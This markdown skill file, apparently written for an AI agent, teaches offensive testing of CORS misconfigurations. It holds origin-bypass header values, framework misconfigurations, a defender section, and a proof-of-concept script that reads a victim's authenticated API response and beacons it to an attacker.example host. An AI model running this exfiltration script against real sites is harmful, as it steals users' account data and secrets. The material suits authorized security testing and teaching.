---
name: offensive-cors
description: Cross-Origin Resource Sharing (CORS) misconfiguration testing. Covers reflected-origin with credentials, null-origin trust, weak origin regex (prefix/suffix/substring and unescaped-dot bypasses), trusting insecure (http) or arbitrary subdomains, and chaining a permissive ACAO plus Access-Control-Allow-Credentials into cross-origin theft of authenticated responses. Explains how to read preflight behavior and build a proof-of-concept fetch. Use this when an API returns Access-Control-Allow-Origin, when a SPA talks to an API on another origin, or when an endpoint serves sensitive authenticated data that a malicious page might read cross-origin. Trigger terms: CORS misconfiguration, ACAO reflection, Access-Control-Allow-Credentials, null origin, origin reflection, cross-origin data theft.
---

# Offensive CORS Misconfiguration

CORS relaxes the same-origin policy by letting a server declare which origins may read its responses. The danger is in the *response headers the server returns*, not the request: if a server reflects the attacker's `Origin` into `Access-Control-Allow-Origin` (ACAO) **and** sets `Access-Control-Allow-Credentials: true`, a malicious page can make the victim's browser send its cookies and read the authenticated response back. The exploit is "read the victim's data from my site," so the high-value targets are authenticated JSON APIs returning secrets, tokens, PII, or anti-CSRF tokens.

## Quick Workflow

1. **Find CORS-enabled endpoints** — anything returning `Access-Control-Allow-Origin`, especially authenticated JSON.
2. **Test origin reflection:** send `Origin: https://evil.example` and read ACAO back.
3. **Check the credentials flag** — reflection only steals authenticated data when `Access-Control-Allow-Credentials: true`.
4. **Test null origin and regex weaknesses** (prefix/suffix/substring, unescaped dot, insecure subdomains).
5. **Build a PoC** fetch from an off-origin page and confirm you read the body.
6. **Record the Origin→ACAO mapping**; strict allowlisting is the fix and the detection key.

## Probing the Policy

Send a crafted `Origin` and classify the response headers:

```http
GET /api/account HTTP/1.1
Host: target.example
Origin: https://evil.example
Cookie: session=...
```

```http
# Dangerous: arbitrary origin reflected WITH credentials
Access-Control-Allow-Origin: https://evil.example
Access-Control-Allow-Credentials: true
```

Classify:
- **ACAO reflects any origin + ACAC true** → critical; cross-origin theft of authenticated data.
- **`Access-Control-Allow-Origin: *`** → readable by anyone, but browsers forbid `*` together with credentials, so impact is limited to data that is sensitive without cookies.
- **ACAO fixed to a real origin** → test the regex weaknesses below before calling it safe.

## Origin Validation Bypasses

Weak origin checks are the common real-world finding. Test each against the reflected value:

```
Origin: null                                  // sandboxed iframe / data: can send null
Origin: https://target.example.evil.example        // suffix match on "target.example"
Origin: https://evil-target.example                 // prefix / substring match
Origin: https://target.example.evil.example         // unescaped dot in regex: target\.example matches
Origin: https://sub.target.example                   // over-broad *.target.example trust
Origin: http://target.example                         // trusting insecure scheme → MITM upgrade
```

The `null` origin is especially useful: a sandboxed iframe (`<iframe sandbox="allow-scripts" srcdoc="...">`) or a `data:`/`file:` context sends `Origin: null`, and many servers explicitly allowlist `null` for convenience.

## Proof of Concept

From an attacker-controlled origin, read the victim's authenticated response:

```html
<script>
fetch('https://target.example/api/account', {credentials:'include'})
  .then(r => r.text())
  .then(d => navigator.sendBeacon('https://attacker.example/x', d));
</script>
```

If the beacon receives the account JSON, the misconfiguration is exploitable. Keep exfil pointed at your own listener and within authorized scope.

## Framework-Specific Sinks

Permissive CORS usually comes from a one-line middleware mistake:

- **Node / Express `cors`:** `cors({origin: true, credentials: true})` reflects *any* Origin with credentials; `origin: (o, cb) => cb(null, true)` is the same trap. A hand-rolled `res.header('Access-Control-Allow-Origin', req.headers.origin)` is the raw version.
- **Spring:** `@CrossOrigin(origins = "*", allowCredentials = "true")`, or a `CorsConfiguration` with `addAllowedOriginPattern("*")` + `setAllowCredentials(true)`.
- **Flask-CORS:** `CORS(app, supports_credentials=True, origins="*")` or a regex that over-matches.
- **ASP.NET Core:** `policy.AllowAnyOrigin().AllowCredentials()` (the framework warns, but apps ship it), or `SetIsOriginAllowed(_ => true)`.
- **Nginx:** `add_header Access-Control-Allow-Origin $http_origin always;` with `Allow-Credentials: true` — reflection at the proxy.

The regex bypasses (suffix/prefix/unescaped-dot) almost always trace to a custom allowlist check like `origin.endswith("target.example")` or an unanchored `target\.example` pattern.

## Worked Example

Target: an authenticated JSON API at `GET /api/account` behind Express `cors({origin: true, credentials: true})`.

Probe with an attacker Origin and the victim's cookie:

```http
GET /api/account HTTP/1.1
Host: target.example
Origin: https://evil.example
Cookie: session=<victim>
```
```http
HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://evil.example
Access-Control-Allow-Credentials: true
Content-Type: application/json

{"email":"victim@target.example","apiKey":"sk_live_9f...","ssn":"***"}
```

The server reflected `evil.example` into ACAO *and* set `Allow-Credentials: true` — the critical combination. A page on `https://evil.example` can now read that body in the victim's session:

```html
<script>
fetch('https://target.example/api/account', {credentials:'include'})
  .then(r => r.text())
  .then(d => navigator.sendBeacon('https://attacker.example/x', d));
</script>
```

Loading this as the authenticated victim sends `account` JSON (including `apiKey`) to the attacker listener. Keep exfil pointed at your own host and in scope; capture the reflected headers and the cross-origin read as evidence.

## Detection / Defender View

CORS is a response-header story, which is exactly what a passive response inspector reads well.

**Request-side markers (probe signal):**
- Requests carrying an `Origin` header that does not match the Host/site origin (especially attacker-looking or `null`), used to elicit the server's ACAO decision.

**Response-side markers (review-tier, effects only):**
- `Access-Control-Allow-Origin` that **reflects the request Origin** (equals a non-self origin) together with `Access-Control-Allow-Credentials: true` — the critical combination, a clear review item.
- `Access-Control-Allow-Origin: null`.
- `Access-Control-Allow-Origin: *` on an endpoint that also returns sensitive data.
- ACAO naming an `http://` origin, or a wildcard subdomain pattern, on a credentialed endpoint.

**Defender fix:** maintain an explicit server-side allowlist of exact origins, never reflect `Origin` blindly, never allowlist `null`, never combine broad ACAO with `Allow-Credentials: true`, and prefer same-origin or a tightly scoped gateway. Validate the full origin string (scheme + host + port), not a substring.

## Engagement Cheatsheet

| Test | Origin sent | Dangerous response |
|---|---|---|
| Reflection | `https://evil.example` | ACAO echoes it + ACAC true |
| Null trust | `null` | `ACAO: null` + ACAC true |
| Suffix | `https://target.example.evil.example` | ACAO reflects |
| Prefix/substring | `https://evil-target.example` | ACAO reflects |
| Unescaped dot | `https://targetXtld...` | regex `target.example` matches |
| Insecure scheme | `http://target.example` | ACAO allows http |
| PoC | fetch(credentials:'include') | body exfiltrated |

## Key References

- OWASP WSTG — Testing Cross Origin Resource Sharing; OWASP HTML5/CORS guidance.
- PortSwigger Web Security Academy — CORS; James Kettle / Evan Johnson CORS misconfiguration research.
- Fetch Standard (WHATWG) — CORS protocol and the credentials + wildcard restriction.
- CWE-942: Permissive Cross-domain Policy with Untrusted Domains.

---
*Contributed by [Nullifidian](https://github.com/Nullifidian).*
